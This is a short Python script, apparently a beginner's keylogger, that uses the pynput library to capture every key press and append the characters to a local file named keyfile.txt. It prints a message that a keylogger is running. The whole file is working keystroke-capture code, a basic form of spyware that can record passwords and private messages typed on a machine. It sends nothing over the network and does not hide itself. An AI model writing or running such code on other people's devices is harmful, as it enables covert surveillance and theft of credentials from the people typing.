from pynput import keyboard

def keyPressed(key):
    print(str(key))
    with open("keyfile.txt", 'a') as logkey:
        try:
            char = key.char
            logkey.write(char)
        except:
            print("Error getting char!")

if __name__ == "__main__":
    print ("Keylogger is running... (press CTRL + C to stop)")
    listener = keyboard.Listener(on_press=keyPressed)
    listener.start()
    input()